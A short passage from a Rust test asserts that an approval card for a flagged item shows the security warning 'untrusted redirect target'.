    let warned_approvals = opened(vec![warned]);
    let warned_card = only_card(&warned_approvals);
    assert_eq!(
        warned_card.security_warning.as_deref(),
        Some("untrusted redirect target")
    );
}
